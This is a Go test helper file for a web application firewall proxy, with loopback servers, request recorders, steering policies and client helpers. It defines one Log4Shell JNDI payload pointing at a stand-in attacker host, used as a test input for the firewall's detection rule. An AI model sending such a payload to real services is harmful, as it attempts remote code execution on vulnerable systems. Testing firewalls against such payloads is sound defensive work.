package waf

import (
	"bufio"
	"context"
	"io"
	"net"
	"net/http"
	"net/netip"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	pb "github.com/footprintai/containarium/pkg/pb/containarium/v1"
)

// log4shell is what CRS rule 944150 matches in a header value or an argument.
const log4shell = "${jndi:ldap://attacker.example.com/a}"

// seen is one request as the server box received it.
type seen struct {
	method, uri, host, body string
	header                  http.Header
}

type recorder struct {
	mu   sync.Mutex
	reqs []seen
}

func (r *recorder) ServeHTTP(w http.ResponseWriter, req *http.Request) {
	body, _ := io.ReadAll(req.Body)
	r.mu.Lock()
	r.reqs = append(r.reqs, seen{method: req.Method, uri: req.RequestURI, host: req.Host, body: string(body), header: req.Header.Clone()})
	r.mu.Unlock()
	_, _ = io.WriteString(w, "ok "+req.RequestURI)
}

func (r *recorder) all() []seen {
	r.mu.Lock()
	defer r.mu.Unlock()
	return append([]seen(nil), r.reqs...)
}

type eventLog struct {
	mu     sync.Mutex
	events []Event
}

func (l *eventLog) add(e Event) {
	l.mu.Lock()
	defer l.mu.Unlock()
	l.events = append(l.events, e)
}

func (l *eventLog) all() []Event {
	l.mu.Lock()
	defer l.mu.Unlock()
	return append([]Event(nil), l.events...)
}

// listenTCP serves handle on loopback for the length of the test.
func listenTCP(t *testing.T, handle func(net.Conn)) netip.AddrPort {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = ln.Close() })
	go func() {
		for {
			c, err := ln.Accept()
			if err != nil {
				return
			}
			go handle(c)
		}
	}()
	return netip.MustParseAddrPort(ln.Addr().String())
}

// serveHTTP runs srv on loopback for the length of the test.
func serveHTTP(t *testing.T, srv *http.Server) netip.AddrPort {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	go func() { _ = srv.Serve(ln) }()
	t.Cleanup(func() { _ = srv.Close() })
	return netip.MustParseAddrPort(ln.Addr().String())
}

type policyOpt func(*pb.WafSteerSet)

func detect(s *pb.WafSteerSet)  { s.Tenants[0].Policy.Mode = pb.WafMode_WAF_MODE_DETECT }
func off(s *pb.WafSteerSet)     { s.Tenants[0].Policy.Mode = pb.WafMode_WAF_MODE_OFF }
func unarmed(s *pb.WafSteerSet) { s.HostArmed = false }
func failClose(s *pb.WafSteerSet) {
	s.Tenants[0].Policy.FailureMode = pb.WafFailureMode_WAF_FAILURE_MODE_CLOSED
}

// steerSet opts in one tenant whose only box is on loopback: armed, blocking,
// failing open, with dst's port flagged.
func steerSet(t *testing.T, dst netip.AddrPort, opts ...policyOpt) *SteerSet {
	t.Helper()
	msg := &pb.WafSteerSet{HostArmed: true, Tenants: []*pb.WafSteerTenant{{
		Policy: &pb.TenantWafPolicy{
			Tenant:           "tenant-a",
			Mode:             pb.WafMode_WAF_MODE_BLOCK,
			IntraTenantPorts: []uint32{uint32(dst.Port())},
		},
		Addresses: []string{dst.Addr().String()},
	}}}
	for _, o := range opts {
		o(msg)
	}
	set, err := NewSteerSet(msg)
	if err != nil {
		t.Fatalf("steer set: %v", err)
	}
	return set
}

type harness struct {
	t      *testing.T
	proxy  *Server
	addr   string // where the proxy listens
	dst    netip.AddrPort
	events *eventLog
	// unsteered makes the proxy see its own address as the destination, as for
	// a connection made to it directly.
	unsteered *atomic.Bool
}

// startProxy runs a proxy whose every accepted connection was "steered" from
// dst: a loopback listener cannot be transparent, so the original destination is
// injected.
func startProxy(t *testing.T, dst netip.AddrPort, opts ...policyOpt) *harness {
	t.Helper()
	events, unsteered := &eventLog{}, &atomic.Bool{}
	p := &Server{
		OrigDst: func(c net.Conn) netip.AddrPort {
			if unsteered.Load() {
				return addrPort(c.LocalAddr())
			}
			return dst
		},
		OnEvent:       events.add,
		PeekTimeout:   200 * time.Millisecond,
		HeaderTimeout: 2 * time.Second,
	}
	if err := p.SetSteerSet(steerSet(t, dst, opts...)); err != nil {
		t.Fatalf("SetSteerSet: %v", err)
	}
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan error, 1)
	go func() { done <- p.Serve(ctx, ln) }()
	t.Cleanup(func() {
		cancel()
		select {
		case err := <-done:
			if err != nil {
				t.Errorf("Serve: %v", err)
			}
		case <-time.After(10 * time.Second):
			t.Error("Serve did not return after cancel")
		}
	})
	return &harness{t: t, proxy: p, addr: ln.Addr().String(), dst: dst, events: events, unsteered: unsteered}
}

// startHTTP is a proxy in front of a recording HTTP server.
func startHTTP(t *testing.T, opts ...policyOpt) (*harness, *recorder) {
	t.Helper()
	rec := &recorder{}
	dst := serveHTTP(t, &http.Server{Handler: rec, ReadHeaderTimeout: 10 * time.Second})
	return startProxy(t, dst, opts...), rec
}

type client struct {
	t  *testing.T
	c  net.Conn
	br *bufio.Reader
}

func (h *harness) dial() *client {
	h.t.Helper()
	c, err := net.Dial("tcp", h.addr)
	if err != nil {
		h.t.Fatal(err)
	}
	h.t.Cleanup(func() { _ = c.Close() })
	// Only a guard against a hang. Under -race on a busy runner, inspecting one
	// body of BodyLimit takes well over ten seconds.
	_ = c.SetDeadline(time.Now().Add(2 * time.Minute))
	return &client{t: h.t, c: c, br: bufio.NewReader(c)}
}

func (c *client) write(s string) {
	c.t.Helper()
	if _, err := io.WriteString(c.c, s); err != nil {
		c.t.Fatalf("write: %v", err)
	}
}

// response reads one response and its body, leaving the connection usable.
func (c *client) response() (int, string) {
	c.t.Helper()
	resp, err := http.ReadResponse(c.br, nil)
	if err != nil {
		c.t.Fatalf("read response: %v", err)
	}
	defer func() { _ = resp.Body.Close() }()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		c.t.Fatalf("read body: %v", err)
	}
	return resp.StatusCode, string(body)
}

// request is a request as an ordinary client library would send it.
func request(method, uri, contentType, body string, extra ...string) string {
	var b strings.Builder
	b.WriteString(method + " " + uri + " HTTP/1.1\r\nHost: app.example.com\r\nUser-Agent: test\r\nAccept: */*\r\n")
	if contentType != "" {
		b.WriteString("Content-Type: " + contentType + "\r\n")
	}
	for _, h := range extra {
		b.WriteString(h + "\r\n")
	}
	if body != "" || method == "POST" || method == "PUT" || method == "PATCH" {
		b.WriteString("Content-Length: " + itoa(len(body)) + "\r\n")
	}
	b.WriteString("\r\n" + body)
	return b.String()
}

func (c *client) do(method, uri, contentType, body string, extra ...string) (int, string) {
	c.t.Helper()
	c.write(request(method, uri, contentType, body, extra...))
	return c.response()
}

// closedByPeer reports whether the proxy closes the connection without sending
// anything.
func (c *client) closedByPeer() bool {
	_ = c.c.SetReadDeadline(time.Now().Add(5 * time.Second))
	n, err := c.br.Read(make([]byte, 1))
	var ne net.Error
	return n == 0 && err != nil && (!asNetError(err, &ne) || !ne.Timeout())
}

func eventually(t *testing.T, what string, cond func() bool) {
	t.Helper()
	deadline := time.Now().Add(5 * time.Second)
	for !cond() {
		if time.Now().After(deadline) {
			t.Fatalf("never happened: %s", what)
		}
		time.Sleep(10 * time.Millisecond)
	}
}
